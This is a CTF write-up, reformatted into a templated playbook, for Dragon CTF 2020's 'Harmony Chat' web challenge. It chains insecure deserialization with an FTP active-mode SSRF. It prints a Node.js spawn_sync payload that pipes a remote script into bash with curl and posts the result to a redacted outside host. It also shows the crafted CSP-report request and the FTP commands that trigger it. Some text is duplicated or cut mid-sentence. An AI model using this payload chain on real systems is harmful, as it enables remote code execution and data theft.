# Harmony Chat [283 points] (27 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01976E7F809B61FE`
> Repository: p4-team/ctf
> Original path: 2020-11-20-dragonctf/harmony_chat/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-11-20-dragonctf/harmony_chat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** 2020 11 20 Dragonctf
**Difficulty:** 

## Description

At first sight, the challenge looks like an IRC-like chat, where you can log in with your name and send messages. The web app also allowed for downloading logs via HTTP and FTP, which seemed exploit-worthy to us. Upon inspecting the source code, we found a very obscure, yet common-sounding library called javascript-serializer, which can serialize and deserialize classes and an endpoint for sending CSP report, which was restricted for localhost: Considering that the validateAndDecodeJSON function returns data parsed by the library mentioned above, we realized it could lead to a simple RCE exploit, as you could just pass a "serialized" Function class with function body.

## Concept

At first sight, the challenge looks like an IRC-like chat, where you can log in with your name and send messages. The web app also allowed for downloading logs via HTTP and FTP, which seemed exploit-worthy to us. Upon inspecting the source code, we found a very obscure, yet common-sounding library called javascript-serializer, which can serialize and deserialize classes and an endpoint for sending CSP report, which was restricted for localhost: Considering that the validateAndDecodeJSON function returns data parsed by the library mentioned above, we realized it could lead to a simple RCE exploit, as you could just pass a "serialized" Function class with function body.

## Objective

Reproduce the documented solution for Harmony Chat [283 points] (27 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Part 0: research
- Part 1: crafting an exploit
- Part 2: SSRF
- Part 3: actual exploiting

## Tools

curl, netcat, strings, file

## Phases

### analysis: Part 0: research

At first sight, the challenge looks like an IRC-like chat, where you can log in with your name and send messages. The web app also allowed for downloading logs via HTTP and FTP, which seemed exploit-worthy to us. Upon inspecting the source code, we found a very obscure, yet common-sounding library called javascript-serializer, which can serialize and deserialize classes and an endpoint for sending CSP report, which was restricted for localhost: Considering that the validateAndDecodeJSON function

```javascript
const handleReport = (req, res) => {
  let data = Buffer.alloc(0)

  req.on("data", chunk => {
    data = Buffer.concat([data, chunk])
  })

  req.on("end", () => {
    res.status(204).end()

    if (!isLocal(req)) {
      return
    }

    try {
      const report = utils.validateAndDecodeJSON(data, REPORT_SCHEMA)
      console.error(generateTextReport(report["csp-report"]))
    } catch (error) {
      console.warn(error)
      return
    }
  })
}
```

**Expected:** returns data parsed by the library mentioned above, we realized it could lead to a simple RCE exploit, as you could just pass a "serialized" Function class with function body.

### exploitation: Part 1: crafting an exploit

It turned out that in newer versions, the Function() constructor in Node.js is somehow sandboxed, without most things like require. One of the ways of getting around it is using weird internal functions, in our case it was process.binding('spawn_sync') to spawn a process. Here's the exploit we ended up using: After minifying the code and putting it into JSON, we started to search for a property we could exploit. As most of the properties were defined in the schema to be strings, it wouldn't be p

```javascript
const generateTextReport = report => {
  ...

  if (report["script-sample"]) {
    text += `Sample      : ${report["script-sample"]}\n`
  }

  ...
}
```

**Expected:** process.binding('spawn_sync').spawn({
	file: '/bin/bash',
	args: [
		'/bin/bash', '-c', 'curl -d \"$(curl https://%REDACTED% | bash)\" https://%REDACTED%/'
	],
	stdio: [
		{type:'pipe',readable:!0,writable:!1},
		{type:'pipe',readable:!1,writable:!0},
		{type:'pipe',readable:!1,writable:!0}
	]});

### analysis: Part 2: SSRF

In the meantime, we started to look for a SSRF exploit, because the CSP report endpoint was being limited only to localhost. We realized that because of the FTP server, we could craft such "chat log" that would be a valid HTTP request, then send that file via FTP active mode to 127.0.0.1:3380. Fortunately, the only limitations were: the line must have : after 0-30 characters (length of the username) the line must be less than 2080 characters long (30 for the username, 2 for the : and 2048 for th

Documented artifact:
POST /csp-report?: HTTP/1.1
Host: 127.0.0.1
Content-Length: 527
Content-Type: application/csp-report

{"csp-report":{"blocked-uri":""(...)

### exploitation: Part 3: actual exploiting

After all that, triggering the actual exploit was as simple as this: (13,52 = (13*256)+52 = 3380)

```bash
nc harmony-1.hackable.software 3321
220 FTP server (nodeftpd) ready
USER f24090d4641cb9b776c2bd5b05446c9d
331 User name okay, need password.
PASS x
230 User logged in, proceed.
PORT 127,0,0,1,13,52
200 OK
RETR 848800924e2316585788974dc12dbbcf
150 Opening ASCII mode data connection
226 Closing data connection, sent 636 bytes
```

## Source

- Repository: `p4-team/ctf`
- Path: `2020-11-20-dragonctf/harmony_chat/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-11-20-dragonctf/harmony_chat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
